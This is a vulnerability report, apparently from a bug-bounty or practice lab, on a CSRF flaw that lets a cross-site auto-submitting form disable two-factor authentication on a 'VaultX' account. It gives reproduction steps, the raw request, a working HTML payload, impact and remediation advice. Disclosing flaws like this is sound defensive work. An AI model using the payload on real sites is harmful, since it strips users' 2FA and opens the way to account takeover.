## Title
VaultX - CSRF in Two-Factor Authentication (2FA) Disable Endpoint

## Description
**Affected URL:** https://mfa.pwnedbox.site/index.php?action=disable2fa (initiated from https://mfa.pwnedbox.site/index.php?action=security)

A Cross-Site Request Forgery (CSRF) vulnerability exists in the Two-Factor Authentication (TOTP) disable endpoint (`/index.php?action=disable2fa`) on `mfa.pwnedbox.site`. When an authenticated user clicks **Disable Two-Factor Authentication**, the application sends an empty `POST` request relying solely on the `PHPSESSID` session cookie without validating an anti-CSRF token, checking `Origin`/`Referer` headers, or requiring a current TOTP code or password confirmation. By tricking a logged-in user into visiting a malicious webpage or link containing an auto-submitting form, an attacker can silently disable 2FA on the victim's account.

## Steps to Reproduce
1. Log in to an account on `https://mfa.pwnedbox.site/` with 2FA enabled and navigate to **Security** (`https://mfa.pwnedbox.site/index.php?action=security`).
2. Click **Disable Two-Factor Authentication** and intercept the `POST /index.php?action=disable2fa` request in a proxy tool (e.g., Burp Suite) to verify that no CSRF token or body parameter is required.
3. Generate and host an HTML page containing an auto-submitting `POST` form targeting `https://mfa.pwnedbox.site/index.php?action=disable2fa`.
4. Open the crafted CSRF link or page in the same browser session while authenticated to VaultX and observe that Two-Factor Authentication is silently disabled (`https://mfa.pwnedbox.site/index.php?action=security&disabled=1`).

## POC (Proof of Concept)
**Target Endpoint:** `https://mfa.pwnedbox.site/index.php?action=disable2fa`

**HTTP Request (Triggered Cross-Site):**
```http
POST /index.php?action=disable2fa HTTP/2
Host: mfa.pwnedbox.site
Cookie: PHPSESSID=5159757b9e5b967b6a9e37a78ae32392
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```
[cite: 52]

**CSRF HTML Payload:**
```html
<html>
  <body onload="document.forms['csrf-poc'].submit()">
    <form hidden name="csrf-poc" method="POST" action="[https://mfa.pwnedbox.site/index.php?action=disable2fa](https://mfa.pwnedbox.site/index.php?action=disable2fa)">
      <input type="submit" value="Submit">
    </form>
  </body>
</html>
```
[cite: 53]

**Visual Evidence:**
- **Account Security** page (`mfa.pwnedbox.site/index.php?action=security`) showing **Authenticator App** status as `Enabled` prior to exploitation.
  <img width="1898" height="947" alt="Screenshot 2026-11-30 163101" src="https://github.com/user-attachments/assets/5f2405b7-55da-4b72-9967-7b32410cbd38" />

- Proxy capture of `POST /index.php?action=disable2fa` with `Content-Length: 0` and no anti-CSRF token.
  <img width="1117" height="768" alt="Screenshot 2026-11-30 163112" src="https://github.com/user-attachments/assets/3ba36c45-f7de-4eb7-85bc-49e954a73c04" />
  
- CSRF PoC Generator creating the auto-submitting HTML form and shareable exploit link (`https://csrf.krazeplanet.com//api/get.php?id=652062e1a...`).
  <img width="1902" height="672" alt="Screenshot 2026-11-30 163202" src="https://github.com/user-attachments/assets/e29807a3-16b6-4770-9f22-9e2f33974a2e" />
  <img width="527" height="243" alt="Screenshot 2026-11-30 163214" src="https://github.com/user-attachments/assets/8dd1e2c1-f31c-4c79-8fe1-b35b71dc111b" />

- Confirmation screen (`mfa.pwnedbox.site/index.php?action=security&disabled=1`) displaying *"Two-factor authentication has been disabled for your account."* with **Authenticator App** status changed to `Disabled`.
  <img width="1670" height="837" alt="Screenshot 2026-11-30 163251" src="https://github.com/user-attachments/assets/2ff027d5-9f77-4485-b051-458397c8a070" />


## Impact
Because a critical security control (2FA) can be disabled without user interaction or re-authentication:
- **Downgrade of Account Security:** Attackers can silently strip multi-factor authentication protection from any logged-in VaultX user who visits an attacker-controlled link.
- **Account Takeover & Unauthorized Withdrawals:** Once 2FA is disabled, an attacker who possesses or compromises the victim's password can sign in and authorize withdrawals without needing a one-time code from the authenticator app.

## Remediation
1. **Implement Anti-CSRF Tokens:** Generate a cryptographically random, per-session or per-request CSRF token, embed it as a hidden input in the 2FA management form, and verify it server-side using a constant-time comparison (`hash_equals()`) before disabling 2FA.
2. **Enforce `SameSite` Cookie Attributes:** Set `SameSite=Lax` or `SameSite=Strict` (alongside `HttpOnly` and `Secure`) on the `PHPSESSID` session cookie so browsers omit session cookies on cross-site `POST` requests.
3. **Require Multi-Factor & Password Verification:** Require the user to enter their current password and a valid TOTP code from their authenticator app before allowing 2FA to be disabled.
